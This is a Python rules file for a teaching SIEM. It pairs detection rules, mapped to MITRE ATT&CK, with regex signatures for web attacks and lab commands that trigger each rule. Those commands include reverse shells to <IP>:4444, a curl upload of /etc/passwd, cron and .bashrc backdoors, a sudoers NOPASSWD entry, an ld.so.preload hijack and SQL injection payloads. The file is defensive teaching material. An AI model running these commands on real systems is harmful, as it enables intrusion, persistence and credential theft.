"""
Detection rules - the brain of SentinelSIEM.

Students: this is the file to read and extend!

A rule is a dict:
  id, name     identifier and one-line description (shown as the alert title)
  level        0-15, the same scale Wazuh uses. Severity is derived from it:
                 0-6 low   7-11 medium   12-14 high   15 critical
  tactic, technique   MITRE ATT&CK mapping ("T1046 Network Service Discovery")
  module       which part of the SIEM feeds the rule (Rules page grouping)
  description  what it means / what the analyst should check
  lab          which lab activity normally triggers it
  match        ALL conditions must be true. Keys are event fields:
                 "field": "value"          equality
                 "field": ["a", "b"]       value is one of the list
                 "field": R(r"regex")      regex search (case-insensitive)
                 "!field": ...             NOT (negates the condition)
               Virtual field "request" = decoded URL + request body (web events)
  threshold    optional {"count": N, "window": seconds, "group_by": ["src_ip"],
                         "distinct": "field"}  (count distinct values instead of events)
  requires_prior  optional {"rules": ["SSH-001"], "within": 600}: fire only if one of
                  those rules already alerted for the same src_ip
  group_by     fields that group hits into one incident (default ["src_ip"])
  ignore       seconds to suppress repeat detections for the same group, like Wazuh's
               "ignore". Default: the threshold window, or 0 (every hit is shown).
"""
import re


def R(pattern):
    return re.compile(pattern, re.I | re.S)


# MITRE ATT&CK enterprise tactics in matrix order (id, name)
TACTICS = [
    ("TA0043", "Reconnaissance"),
    ("TA0042", "Resource Development"),
    ("TA0001", "Initial Access"),
    ("TA0002", "Execution"),
    ("TA0003", "Persistence"),
    ("TA0004", "Privilege Escalation"),
    ("TA0005", "Defense Evasion"),
    ("TA0006", "Credential Access"),
    ("TA0007", "Discovery"),
    ("TA0008", "Lateral Movement"),
    ("TA0009", "Collection"),
    ("TA0011", "Command and Control"),
    ("TA0010", "Exfiltration"),
    ("TA0040", "Impact"),
]

# --- payload signatures -------------------------------------------------------
SQLI = R(r"(\bunion\b[\s\S]{0,40}\bselect\b|'\s*(or|and)\s+'?\w*'?\s*=\s*'?\w|\bor\s+1\s*=\s*1"
         r"|information_schema|@@version|\bselect\b.{1,80}\bfrom\b|'\s*(--|#)|;\s*(drop|insert|update|delete)\s"
         r"|\border\s+by\s+\d+|load_file\s*\(|into\s+(out|dump)file|group_concat\s*\(|concat(_ws)?\s*\(|0x[0-9a-f]{6,}"
         r"|\b(user|database|version)\s*\(\s*\))")
BLIND_SQLI = R(r"(\bsleep\s*\(\s*\d|benchmark\s*\(|waitfor\s+delay|pg_sleep|\b(and|or)\s+\d+\s*[=<>]\s*\d+"
               r"|\b(and|or)\s+'[^']*'\s*=\s*'|substr(ing)?\s*\(|\bascii\s*\(|\bord\s*\(|\bmid\s*\("
               r"|length\s*\(\s*(database|user|version)|\bif\s*\([^)]*,)")
XSS = R(r"(<\s*script|javascript:|on(error|load|mouseover|focus)\s*=|<\s*(img|svg|iframe|body)[^>]*>|document\.(cookie|location)|alert\s*\()")
TRAVERSAL = R(r"(\.\./|\.\.\\|/etc/(passwd|shadow|hosts)|php://|file://|expect://|data://|/proc/self|c:\\windows|boot\.ini)")
CMDI = R(r"((;|\|\|?|&&|`|\$\()\s*(cat|ls|id|whoami|uname|nc|ncat|netcat|wget|curl|bash|sh|ping|ifconfig|ip|pwd|echo|python|perl|php|nslookup)\b)")
SCANNER_UA = R(r"(sqlmap|nikto|nmap|masscan|dirbuster|\bdirb\b|gobuster|wfuzz|ffuf|hydra|wpscan|nessus|openvas|acunetix"
               r"|burp|zgrab|whatweb|feroxbuster|nuclei|w3af|arachni|skipfish|zap)")
PRIV_GROUP = R(r"group '?`?(sudo|wheel|root|adm|admin|docker|lxd|disk|shadow)\b")

FIM_ACTIONS = ["fim_modified", "fim_added", "fim_deleted"]


def _proc(rid, category, name, level, tactic, technique, description, lab):
    """Rule fed by the process monitor (procmon.py classifies the tool)."""
    return {"id": rid, "name": name, "level": level, "tactic": tactic, "technique": technique,
            "module": "Process monitor", "description": description, "lab": lab,
            "match": {"action": "tool_exec", "service": category},
            "group_by": ["host", "process"], "ignore": 0}


def _fim(rid, category, name, level, tactic, technique, description, lab):
    """Rule fed by file integrity monitoring (fim.py)."""
    return {"id": rid, "name": name, "level": level, "tactic": tactic, "technique": technique,
            "module": "File integrity", "description": description, "lab": lab,
            "match": {"action": FIM_ACTIONS, "service": category},
            "group_by": ["host", "path"], "ignore": 0}


RULES = [
    # ======================= Network sensor: reconnaissance ===================
    {"id": "NET-001", "name": "TCP port scan detected", "level": 12, "module": "Network IDS",
     "tactic": "Discovery", "technique": "T1046 Network Service Discovery",
     "description": "One source sent SYNs to 20+ ports of a host within 10 s (nmap -sS / -sT / -p-, Nessus). "
                    "The message says when the probes carry the nmap SYN-scan fingerprint.",
     "lab": "nmap -sS <IP>, nmap -p- <IP>, nmap 127.0.0.1",
     "match": {"action": "port_scan"}, "group_by": ["src_ip", "dst_ip"]},
    {"id": "NET-002", "name": "Host discovery sweep", "level": 6, "module": "Network IDS",
     "tactic": "Discovery", "technique": "T1018 Remote System Discovery",
     "description": "One source sent ARP/ICMP probes to many addresses (nmap -sn, netdiscover, bettercap net.probe).",
     "lab": "nmap -sn <network>, netdiscover, bettercap net.probe on",
     "match": {"action": "host_sweep"}},
    {"id": "NET-003", "name": "Stealth scan / OS fingerprinting probes", "level": 13, "module": "Network IDS",
     "tactic": "Discovery", "technique": "T1046 Network Service Discovery",
     "description": "Abnormal TCP flag combinations (NULL, FIN, XMAS, SYN+FIN) typical of nmap -O, -A, -sN, -sF, -sX.",
     "lab": "nmap -O <IP>, nmap -A <IP>, nmap -sX <IP>",
     "match": {"action": "stealth_scan"}, "group_by": ["src_ip", "dst_ip"]},
    {"id": "NET-009", "name": "UDP port scan detected", "level": 10, "module": "Network IDS",
     "tactic": "Discovery", "technique": "T1046 Network Service Discovery",
     "description": "One source sent UDP datagrams to 20+ ports of a host within 10 s (nmap -sU).",
     "lab": "nmap -sU --top-ports 50 <IP>",
     "match": {"action": "udp_scan"}, "group_by": ["src_ip", "dst_ip"]},
    {"id": "NET-010", "name": "Horizontal scan (one port, many hosts)", "level": 10, "module": "Network IDS",
     "tactic": "Discovery", "technique": "T1046 Network Service Discovery",
     "description": "One source probed the same port on 15+ hosts within 10 s (nmap -p 22 <network>, masscan).",
     "lab": "nmap -p 22,445 192.168.56.0/24",
     "match": {"action": "horizontal_scan"}, "group_by": ["src_ip", "dst_port"]},
    {"id": "NET-011", "name": "Sustained scanning from one source", "level": 15, "module": "Correlation",
     "tactic": "Discovery", "technique": "T1046 Network Service Discovery",
     "description": "The same source triggered 3+ port-scan detections within 10 minutes: an active reconnaissance "
                    "campaign, not a one-off. Block or isolate the source.",
     "lab": "Run nmap three times against the same target within 10 minutes",
     "match": {"action": ["port_scan", "udp_scan", "stealth_scan"]},
     "threshold": {"count": 3, "window": 600, "group_by": ["src_ip"]}},
    {"id": "NET-012", "name": "Port scan seen in firewall logs", "level": 10, "module": "Log analysis",
     "tactic": "Discovery", "technique": "T1046 Network Service Discovery",
     "description": "The host firewall (ufw / iptables LOG) blocked connections to 15+ different ports from one source in 60 s.",
     "lab": "Enable ufw logging on the victim, then nmap it",
     "match": {"action": "firewall_block"},
     "threshold": {"count": 15, "window": 60, "group_by": ["src_ip"], "distinct": "dst_port"}},

    # ======================= Network sensor: attacks ===========================
    {"id": "NET-004", "name": "ARP spoofing / cache poisoning", "level": 15, "module": "Network IDS",
     "tactic": "Credential Access", "technique": "T1557.002 ARP Cache Poisoning",
     "description": "An IP address suddenly announced a different MAC address. Likely Man-in-the-Middle. src_ip = owner of the attacking MAC.",
     "lab": "bettercap arp.spoof on, arpspoof, ettercap",
     "match": {"action": "arp_spoof"}, "group_by": ["src_ip", "dst_ip"]},
    {"id": "NET-005", "name": "Flood / Denial of Service", "level": 13, "module": "Network IDS",
     "tactic": "Impact", "technique": "T1498 Network Denial of Service",
     "description": "Very high SYN or ICMP packet rate towards one host (hping3 --flood, ping -f).",
     "lab": "hping3 -S --flood -p 80 <IP>",
     "match": {"action": "flood"}, "group_by": ["src_ip", "dst_ip"]},
    {"id": "NET-006", "name": "Connection on backdoor / shell port", "level": 15, "module": "Network IDS",
     "tactic": "Command and Control", "technique": "T1571 Non-Standard Port",
     "description": "TCP connection on a port used by bind/reverse shells (4444 Metasploit default, 6200 vsftpd backdoor, "
                    "1524 ingreslock, ...). Check whether the host is compromised.",
     "lab": "Any Metasploit exploit with default payload; nc <IP> 1524",
     "match": {"action": "suspicious_port"}, "group_by": ["src_ip", "dst_ip", "dst_port"]},
    {"id": "NET-007", "name": "Cleartext credentials on the wire", "level": 9, "module": "Network IDS",
     "tactic": "Credential Access", "technique": "T1040 Network Sniffing",
     "description": "A username/password was sent unencrypted (FTP, HTTP form, ...). Anyone sniffing the network can steal it.",
     "lab": "FTP / DVWA login, SET credential harvester, passive sniffing lab",
     "match": {"action": "cleartext_creds"}, "group_by": ["src_ip", "dst_ip", "service"]},
    {"id": "NET-008", "name": "High connection rate to an auth service", "level": 10, "module": "Network IDS",
     "tactic": "Credential Access", "technique": "T1110 Brute Force",
     "description": "Many new TCP connections to the same login service from one source (seen on the network, works even for encrypted SSH).",
     "lab": "hydra, medusa, msf auxiliary/scanner/ssh/ssh_login",
     "match": {"action": "conn_burst"}, "group_by": ["src_ip", "dst_ip", "dst_port"]},

    # ======================= Exploitation (Metasploitable) ====================
    {"id": "EXP-001", "name": "vsftpd 2.3.4 backdoor trigger (CVE-2011-2523)", "level": 15, "module": "Network IDS",
     "tactic": "Initial Access", "technique": "T1190 Exploit Public-Facing Application",
     "description": "FTP USER command containing ':)' - this opens a root shell on port 6200. Look for NET-006 on port 6200 next.",
     "lab": "msf exploit/unix/ftp/vsftpd_234_backdoor",
     "match": {"action": "ftp_backdoor"}, "group_by": ["src_ip", "dst_ip"]},
    {"id": "EXP-002", "name": "Samba usermap_script exploit (CVE-2007-2447)", "level": 15, "module": "Network IDS",
     "tactic": "Initial Access", "technique": "T1190 Exploit Public-Facing Application",
     "description": "Shell metacharacters (`...`, nohup, /bin/sh) inside an SMB username. Command execution as root on the Samba server.",
     "lab": "msf exploit/multi/samba/usermap_script",
     "match": {"action": "smb_exploit"}, "group_by": ["src_ip", "dst_ip"]},
    {"id": "EXP-003", "name": "UnrealIRCd backdoor (CVE-2010-2075)", "level": 15, "module": "Network IDS",
     "tactic": "Initial Access", "technique": "T1190 Exploit Public-Facing Application",
     "description": "IRC data starting with 'AB;' - triggers the backdoored UnrealIRCd on port 6667.",
     "lab": "msf exploit/unix/irc/unreal_ircd_3281_backdoor",
     "match": {"action": "irc_backdoor"}, "group_by": ["src_ip", "dst_ip"]},
    {"id": "EXP-004", "name": "Remote shell command in network traffic", "level": 13, "module": "Network IDS",
     "tactic": "Execution", "technique": "T1059.004 Unix Shell",
     "description": "Typical post-exploitation commands (id, whoami, uname -a, cat /etc/passwd) seen in cleartext TCP traffic.",
     "lab": "Interacting with a Metasploit command shell session",
     "match": {"action": "shell_command"}, "group_by": ["src_ip", "dst_ip"]},

    # ======================= Log analysis: authentication =====================
    {"id": "SSH-001", "name": "SSH brute force", "level": 12, "module": "Log analysis",
     "tactic": "Credential Access", "technique": "T1110.001 Password Guessing",
     "description": "5+ failed SSH logins from one source within 60 s.",
     "lab": "msf auxiliary/scanner/ssh/ssh_login, hydra -l root -P list ssh://<IP>",
     "match": {"service": "ssh", "action": ["login_failed", "invalid_user"]},
     "threshold": {"count": 5, "window": 60, "group_by": ["src_ip"]}},
    {"id": "SSH-002", "name": "SSH username enumeration", "level": 8, "module": "Log analysis",
     "tactic": "Discovery", "technique": "T1087 Account Discovery",
     "description": "Several logins attempted with usernames that do not exist.",
     "lab": "msf auxiliary/scanner/ssh/ssh_enumusers",
     "match": {"service": "ssh", "action": "invalid_user"},
     "threshold": {"count": 3, "window": 120, "group_by": ["src_ip"], "distinct": "user"}},
    {"id": "SSH-003", "name": "SSH banner grab / version probe", "level": 5, "module": "Log analysis",
     "tactic": "Discovery", "technique": "T1046 Network Service Discovery",
     "description": "A client connected to SSH and disconnected without logging in (nc, nmap -sV, banner grabbing).",
     "lab": "nc <IP> 22, nmap -sV <IP>",
     "match": {"service": "ssh", "action": "service_probe"}},
    {"id": "AUTH-001", "name": "Brute force (FTP / Telnet / dashboard / other)", "level": 12, "module": "Log analysis",
     "tactic": "Credential Access", "technique": "T1110.001 Password Guessing",
     "description": "5+ failed logins to a non-SSH service from one source within 60 s. Includes failed logins to this dashboard.",
     "lab": "hydra -L users -P pass ftp://<IP>, msf auxiliary/scanner/ftp/ftp_login",
     "match": {"action": "login_failed", "!service": ["ssh", "su", "sudo"]},
     "threshold": {"count": 5, "window": 60, "group_by": ["src_ip", "service"]},
     "group_by": ["src_ip", "service"]},
    {"id": "AUTH-002", "name": "Successful login after brute force", "level": 15, "module": "Correlation",
     "tactic": "Initial Access", "technique": "T1078 Valid Accounts",
     "description": "A source that was brute forcing has now logged in successfully - the password was probably guessed. "
                    "Treat the account as compromised.",
     "lab": "Brute force that finds msfadmin/msfadmin",
     "match": {"action": "login_success"},
     "requires_prior": {"rules": ["SSH-001", "AUTH-001", "NET-008"], "within": 1800},
     "group_by": ["src_ip", "service", "user"]},
    {"id": "AUTH-003", "name": "Root login", "level": 12, "module": "Log analysis",
     "tactic": "Privilege Escalation", "technique": "T1078.003 Local Accounts",
     "description": "Someone logged in directly as root. Usually forbidden by policy.",
     "lab": "ssh root@<IP>, telnet as root",
     "match": {"action": "login_success", "user": "root"}, "group_by": ["src_ip", "host"]},
    {"id": "AUTH-004", "name": "sudo / su authentication failure", "level": 5, "module": "Log analysis",
     "tactic": "Privilege Escalation", "technique": "T1548.003 Sudo and Sudo Caching",
     "description": "A wrong password was typed for sudo or su. Many in a row can mean password guessing for root.",
     "lab": "sudo -k; sudo id  (type a wrong password)",
     "match": {"action": ["sudo_failed", "su_failed"]}, "group_by": ["host"], "ignore": 5},
    {"id": "AUTH-005", "name": "User password changed", "level": 5, "module": "Log analysis",
     "tactic": "Persistence", "technique": "T1098 Account Manipulation",
     "description": "An account password was changed (passwd, chpasswd). Verify the owner did it.",
     "lab": "sudo passwd <user>",
     "match": {"action": "password_changed"}, "group_by": ["host", "user"]},
    {"id": "PRIV-001", "name": "Privilege escalation to root (su/sudo/pkexec)", "level": 3, "module": "Log analysis",
     "tactic": "Privilege Escalation", "technique": "T1548.003 Sudo and Sudo Caching",
     "description": "A user became root using su, sudo or pkexec. Normal for administrators; check the command that was run.",
     "lab": "sudo su / sudo -i, or any sudo command",
     "match": {"action": "privilege_escalation"}, "group_by": ["host", "user"]},
    {"id": "PRIV-002", "name": "User added to a privileged group", "level": 12, "module": "Log analysis",
     "tactic": "Privilege Escalation", "technique": "T1098 Account Manipulation",
     "description": "An account was added to sudo / wheel / root / adm / docker / lxd: it now has (or can get) root rights.",
     "lab": "sudo usermod -aG sudo hacker",
     "match": {"action": "group_member_added", "message": PRIV_GROUP}, "group_by": ["host", "user"]},
    {"id": "PRIV-003", "name": "Unauthorized sudo attempt", "level": 10, "module": "Log analysis",
     "tactic": "Privilege Escalation", "technique": "T1548.003 Sudo and Sudo Caching",
     "description": "A user who is not in sudoers tried to run sudo.",
     "lab": "As an unprivileged user: sudo id",
     "match": {"action": "sudo_denied"}, "group_by": ["host", "user"]},
    {"id": "PERS-001", "name": "New local user created", "level": 12, "module": "Log analysis",
     "tactic": "Persistence", "technique": "T1136.001 Create Local Account",
     "description": "A new account was created. Attackers add users to keep access.",
     "lab": "sudo useradd hacker (post-exploitation)",
     "match": {"action": "user_created"}, "group_by": ["host", "user"]},
    {"id": "ACCT-001", "name": "Local user deleted", "level": 8, "module": "Log analysis",
     "tactic": "Impact", "technique": "T1531 Account Access Removal",
     "description": "An account was removed. Attackers delete accounts to lock out administrators or clean up.",
     "lab": "sudo userdel hacker",
     "match": {"action": "user_deleted"}, "group_by": ["host", "user"]},

    # ======================= Web application attacks (DVWA) ===================
    {"id": "WEB-001", "name": "SQL injection attempt", "level": 12, "module": "Web",
     "tactic": "Initial Access", "technique": "T1190 Exploit Public-Facing Application",
     "description": "SQL syntax (UNION SELECT, ' OR 1=1, information_schema, ...) inside a web request.",
     "lab": "DVWA > SQL Injection: 1' OR '1'='1, 1' UNION SELECT user,password FROM users#",
     "match": {"category": "web", "request": SQLI, "!request": BLIND_SQLI}, "ignore": 3},
    {"id": "WEB-002", "name": "Blind SQL injection attempt", "level": 12, "module": "Web",
     "tactic": "Initial Access", "technique": "T1190 Exploit Public-Facing Application",
     "description": "Boolean / time based SQL probes (AND 1=1, SLEEP(5), SUBSTRING(), ASCII()).",
     "lab": "DVWA > SQL Injection (Blind): 1' AND SLEEP(5)#, 1' AND 1=2#",
     "match": {"category": "web", "request": BLIND_SQLI}, "ignore": 3},
    {"id": "WEB-003", "name": "Automated SQL injection (sqlmap-like)", "level": 15, "module": "Web",
     "tactic": "Initial Access", "technique": "T1190 Exploit Public-Facing Application",
     "description": "15+ SQL injection payloads from one source in 60 s - an automated tool such as sqlmap.",
     "lab": "sqlmap -u 'http://<IP>/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit' --cookie=...",
     "match": {"category": "web", "request": R(SQLI.pattern + "|" + BLIND_SQLI.pattern)},
     "threshold": {"count": 15, "window": 60, "group_by": ["src_ip"]}},
    {"id": "WEB-004", "name": "Cross-site scripting (XSS) attempt", "level": 10, "module": "Web",
     "tactic": "Initial Access", "technique": "T1189 Drive-by Compromise",
     "description": "HTML / JavaScript injection in a web request.",
     "lab": "DVWA > XSS: <script>alert(1)</script>",
     "match": {"category": "web", "request": XSS}},
    {"id": "WEB-005", "name": "Path traversal / file inclusion", "level": 12, "module": "Web",
     "tactic": "Discovery", "technique": "T1083 File and Directory Discovery",
     "description": "../ sequences, /etc/passwd or php:// wrappers in a request (LFI/RFI).",
     "lab": "DVWA > File Inclusion: ?page=../../../../etc/passwd",
     "match": {"category": "web", "request": TRAVERSAL}},
    {"id": "WEB-006", "name": "OS command injection", "level": 15, "module": "Web",
     "tactic": "Execution", "technique": "T1059.004 Unix Shell",
     "description": "Shell separators followed by a command (;id, |whoami, && cat ...) in a web request.",
     "lab": "DVWA > Command Injection: 127.0.0.1; cat /etc/passwd",
     "match": {"category": "web", "request": CMDI}},
    {"id": "WEB-007", "name": "Web vulnerability scanner", "level": 9, "module": "Web",
     "tactic": "Reconnaissance", "technique": "T1595.002 Vulnerability Scanning",
     "description": "User-Agent of a known scanner (sqlmap, nikto, nmap NSE, whatweb, gobuster, Nessus...).",
     "lab": "nikto -h <IP>, whatweb <IP>, nmap --script http-title",
     "match": {"category": "web", "user_agent": SCANNER_UA}, "ignore": 120},
    {"id": "WEB-008", "name": "Directory / file brute force (logs)", "level": 10, "module": "Web",
     "tactic": "Reconnaissance", "technique": "T1595.003 Wordlist Scanning",
     "description": "30+ HTTP 404 responses for one client in 60 s (dirb, gobuster, nikto).",
     "lab": "dirb http://<IP>/, gobuster dir -u http://<IP> -w wordlist",
     "match": {"category": "web", "status": 404},
     "threshold": {"count": 30, "window": 60, "group_by": ["src_ip"]}},
    {"id": "WEB-009", "name": "Directory / file brute force (network)", "level": 10, "module": "Network IDS",
     "tactic": "Reconnaissance", "technique": "T1595.003 Wordlist Scanning",
     "description": "Network sensor saw 30+ HTTP 404 responses to one client in 30 s.",
     "lab": "dirb http://<IP>/",
     "match": {"action": "dir_bruteforce"}},

    # ======================= Process monitor (host IDS) =======================
    # procmon.py recognises the tool and puts its category in the `service` field.
    _proc("PROC-001", "portscan", "Port scanner executed (nmap / masscan)", 12,
          "Discovery", "T1046 Network Service Discovery",
          "A network port scanner was started on this host. Confirm it is an authorised test; check the target in the command line.",
          "nmap -sS 127.0.0.1, nmap -p- <IP>, masscan"),
    _proc("PROC-002", "portscan_aggressive", "Aggressive / scripted nmap scan (-A, -O, -sC, --script)", 15,
          "Reconnaissance", "T1595.002 Vulnerability Scanning",
          "nmap with OS detection, default/vuln scripts or -A. This actively probes for vulnerabilities and is very noisy.",
          "nmap -A <IP>, nmap -O <IP>, nmap --script vuln <IP>"),
    _proc("PROC-003", "discovery", "Host discovery / ping sweep tool", 7,
          "Discovery", "T1018 Remote System Discovery",
          "A tool that finds live hosts on the network was started (nmap -sn, netdiscover, arp-scan, fping).",
          "nmap -sn 192.168.56.0/24, netdiscover -r <net>, arp-scan -l"),
    _proc("PROC-004", "bruteforce", "Password brute-force tool executed", 13,
          "Credential Access", "T1110 Brute Force",
          "An online password guessing / spraying tool was started (hydra, medusa, ncrack, netexec).",
          "hydra -l root -P rockyou.txt ssh://<IP>"),
    _proc("PROC-005", "webfuzz", "Web content brute forcer executed", 10,
          "Reconnaissance", "T1595.003 Wordlist Scanning",
          "A directory / parameter fuzzer was started (gobuster, dirb, ffuf, wfuzz, feroxbuster).",
          "gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt"),
    _proc("PROC-006", "vulnscan", "Vulnerability scanner executed", 12,
          "Reconnaissance", "T1595.002 Vulnerability Scanning",
          "A vulnerability scanner was started (nikto, nuclei, wpscan, whatweb, wapiti).",
          "nikto -h http://<IP>, whatweb <IP>"),
    _proc("PROC-007", "webexploit", "Web exploitation tool executed (sqlmap, commix)", 14,
          "Initial Access", "T1190 Exploit Public-Facing Application",
          "An automatic web exploitation tool was started. Expect WEB-001/002/003 alerts on the target.",
          "sqlmap -u 'http://<IP>/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit' --batch"),
    _proc("PROC-008", "exploitfw", "Exploitation framework started (Metasploit)", 13,
          "Resource Development", "T1588.002 Tool",
          "An exploitation framework was launched (msfconsole, armitage, routersploit, BeEF, SET).",
          "msfconsole"),
    _proc("PROC-009", "exploitsearch", "Exploit database searched (searchsploit)", 5,
          "Resource Development", "T1588.005 Exploits",
          "Someone searched Exploit-DB for public exploits.",
          "searchsploit vsftpd 2.3.4"),
    _proc("PROC-010", "payload", "Payload generator executed (msfvenom)", 13,
          "Resource Development", "T1587.001 Malware",
          "A malicious payload / implant was generated on this host.",
          "msfvenom -p linux/x64/shell_reverse_tcp LHOST=<IP> LPORT=4444 -f elf -o shell.elf"),
    _proc("PROC-011", "revshell", "Reverse / bind shell command", 15,
          "Execution", "T1059.004 Unix Shell",
          "A command that connects a shell to the network was run (nc -e, bash -i >& /dev/tcp, python pty, socat exec). "
          "If you did not do this, the host is probably compromised.",
          "nc -e /bin/bash <IP> 4444, bash -c 'bash -i >& /dev/tcp/<IP>/4444 0>&1'"),
    _proc("PROC-012", "listener", "Netcat / socat listener opened", 10,
          "Command and Control", "T1571 Non-Standard Port",
          "A raw TCP listener was opened - usually to catch a reverse shell.",
          "nc -lvnp 4444"),
    _proc("PROC-013", "cracker", "Password cracking tool executed", 9,
          "Credential Access", "T1110.002 Password Cracking",
          "Offline password cracking (john, hashcat, aircrack-ng, fcrackzip).",
          "john --wordlist=rockyou.txt hashes.txt"),
    _proc("PROC-014", "mitm", "Adversary-in-the-middle / spoofing tool", 14,
          "Credential Access", "T1557 Adversary-in-the-Middle",
          "ARP/DNS/LLMNR spoofing tool started (bettercap, ettercap, arpspoof, responder).",
          "bettercap -iface eth0, arpspoof -i eth0 -t <victim> <gateway>"),
    _proc("PROC-015", "sniffer", "Packet sniffer started", 5,
          "Credential Access", "T1040 Network Sniffing",
          "Network traffic capture was started (tcpdump, tshark, wireshark). Normal for admins, also used to steal credentials.",
          "tcpdump -i eth0, wireshark"),
    _proc("PROC-016", "dos", "Denial-of-service tool executed", 13,
          "Impact", "T1498 Network Denial of Service",
          "A flooding / slow-request DoS tool was started (hping3 --flood, slowloris, t50).",
          "hping3 -S --flood -p 80 <IP>"),
    _proc("PROC-017", "privesc_enum", "Privilege-escalation enumeration script", 12,
          "Discovery", "T1082 System Information Discovery",
          "A local privilege-escalation checker ran (linpeas, LinEnum, lse, pspy, linux-exploit-suggester).",
          "./linpeas.sh"),
    _proc("PROC-018", "enum", "Network share / service enumeration tool", 8,
          "Discovery", "T1135 Network Share Discovery",
          "SMB/NFS/SNMP/LDAP enumeration (enum4linux, smbmap, smbclient -L, rpcclient, snmpwalk).",
          "enum4linux -a <IP>, smbclient -L //<IP> -N"),
    _proc("PROC-019", "osint", "OSINT / DNS reconnaissance tool", 4,
          "Reconnaissance", "T1590 Gather Victim Network Information",
          "Passive / DNS reconnaissance (theHarvester, amass, subfinder, dnsrecon, dnsenum).",
          "theHarvester -d example.com -b all"),
    _proc("PROC-020", "lateral", "Remote execution / lateral movement tool", 13,
          "Lateral Movement", "T1021 Remote Services",
          "A remote command execution tool was used (impacket psexec/wmiexec/smbexec, evil-winrm).",
          "impacket-psexec administrator@<IP>, evil-winrm -i <IP> -u user -p pass"),
    _proc("PROC-021", "credaccess", "Credential store accessed (/etc/shadow, secretsdump)", 13,
          "Credential Access", "T1003.008 /etc/passwd and /etc/shadow",
          "A command read password hashes (cat /etc/shadow, unshadow) or ran a credential dumper (secretsdump, pypykatz).",
          "sudo cat /etc/shadow"),
    _proc("PROC-022", "logwipe", "Log deletion / anti-forensics", 12,
          "Defense Evasion", "T1070.002 Clear Linux or Mac System Logs",
          "Logs were deleted, truncated or shredded (rm /var/log/..., journalctl --vacuum, shred).",
          "sudo journalctl --vacuum-time=1s, shred -u file"),
    _proc("PROC-023", "timestomp", "File timestamp manipulation (timestomp)", 7,
          "Defense Evasion", "T1070.006 Timestomp",
          "touch was used to set a fake timestamp (-d, -t, -r) - hides when a file was really changed.",
          "touch -d '2020-01-01' backdoor.sh"),
    _proc("PROC-024", "permmod", "Immutable attribute changed (chattr)", 7,
          "Defense Evasion", "T1222.002 Linux and Mac File and Directory Permissions Modification",
          "chattr +i / -i: makes files undeletable (attackers protect backdoors) or unlocks protected files.",
          "sudo chattr +i /etc/passwd"),
    _proc("PROC-025", "archive", "Sensitive data archived", 8,
          "Collection", "T1560.001 Archive via Utility",
          "tar / zip / 7z of /etc, /root, /home or credential files - typical staging before exfiltration.",
          "tar czf /tmp/loot.tgz /etc /home"),
    _proc("PROC-026", "exfil", "File upload from the command line (possible exfiltration)", 10,
          "Exfiltration", "T1048 Exfiltration Over Alternative Protocol",
          "curl / wget uploading a local file to a remote server.",
          "curl -T /tmp/loot.tgz http://<IP>:8080/, curl -F file=@/etc/passwd http://<IP>/"),
    _proc("PROC-027", "tunnel", "Tunnelling / pivoting tool", 10,
          "Command and Control", "T1572 Protocol Tunneling",
          "A port-forward / SOCKS / VPN-over-SSH pivot was started (ssh -D/-L/-R, chisel, ligolo, sshuttle, proxychains).",
          "ssh -D 1080 user@<IP>, chisel server --reverse"),
    _proc("PROC-028", "fileserver", "Ad-hoc file server started (tool staging)", 6,
          "Command and Control", "T1105 Ingress Tool Transfer",
          "A quick web server was started to transfer tools (python -m http.server, php -S, updog).",
          "python3 -m http.server 8080"),

    # ======================= File integrity monitoring ========================
    _fim("FIM-001", "accounts", "User / group database modified", 10,
         "Persistence", "T1098 Account Manipulation",
         "/etc/passwd, /etc/shadow or /etc/group changed: a user, password or group membership was modified.",
         "sudo useradd hacker, sudo passwd kali"),
    _fim("FIM-002", "sudoers", "sudoers configuration changed", 13,
         "Privilege Escalation", "T1548.003 Sudo and Sudo Caching",
         "Who-can-run-what-as-root was changed (/etc/sudoers, /etc/sudoers.d/*). A classic backdoor: 'hacker ALL=(ALL) NOPASSWD:ALL'.",
         "echo 'hacker ALL=(ALL) NOPASSWD:ALL' | sudo tee /etc/sudoers.d/hacker"),
    _fim("FIM-003", "ssh_keys", "SSH authorized_keys changed", 13,
         "Persistence", "T1098.004 SSH Authorized Keys",
         "A key was added to or removed from authorized_keys - whoever owns that key can log in without a password.",
         "echo 'ssh-ed25519 AAAA... attacker' >> ~/.ssh/authorized_keys"),
    _fim("FIM-004", "cron", "Cron job added or changed", 12,
         "Persistence", "T1053.003 Cron",
         "A scheduled task file changed (/etc/crontab, /etc/cron.d, user crontabs). Check what it runs.",
         "(crontab -l; echo '* * * * * nc -e /bin/sh <IP> 4444') | crontab -"),
    _fim("FIM-005", "systemd", "systemd service / timer added or changed", 12,
         "Persistence", "T1543.002 Systemd Service",
         "A unit file under /etc/systemd/system changed: a program will start at boot.",
         "sudo cp evil.service /etc/systemd/system/"),
    _fim("FIM-006", "preload", "Dynamic linker hijacking (/etc/ld.so.preload)", 15,
         "Defense Evasion", "T1574.006 Dynamic Linker Hijacking",
         "/etc/ld.so.preload changed: a library is injected into every program. Typical of userland rootkits.",
         "echo /tmp/evil.so | sudo tee /etc/ld.so.preload"),
    _fim("FIM-007", "pam", "PAM authentication configuration changed", 14,
         "Credential Access", "T1556.003 Pluggable Authentication Modules",
         "A file under /etc/pam.d changed. Malicious PAM modules can log passwords or accept a master password.",
         "Edit /etc/pam.d/common-auth"),
    _fim("FIM-008", "shell_init", "Shell start-up file modified", 9,
         "Persistence", "T1546.004 Unix Shell Configuration Modification",
         ".bashrc / /etc/profile / rc.local changed: commands added there run at every login.",
         "echo 'nc -e /bin/sh <IP> 4444 &' >> ~/.bashrc"),
    _fim("FIM-009", "config", "Security-relevant configuration file changed", 7,
         "Impact", "T1565.001 Stored Data Manipulation",
         "/etc/hosts or /etc/ssh/sshd_config changed (local DNS hijack, PermitRootLogin, ...).",
         "echo '1.2.3.4 bank.com' | sudo tee -a /etc/hosts"),
]


def severity_for_level(level):
    """Wazuh 4.x severity bands."""
    level = int(level or 0)
    if level >= 15:
        return "critical"
    if level >= 12:
        return "high"
    if level >= 7:
        return "medium"
    return "low"


for _r in RULES:
    _r.setdefault("module", "Log analysis")
    _r["severity"] = severity_for_level(_r["level"])

TECHNIQUE_RE = re.compile(r"^(T\d{4}(?:\.\d{3})?)\s*(.*)$")


def split_technique(text):
    """'T1046 Network Service Discovery' -> ('T1046', 'Network Service Discovery')."""
    m = TECHNIQUE_RE.match((text or "").strip())
    if not m:
        return "", (text or "").strip()
    return m.group(1), m.group(2)


def mitre_url(tid):
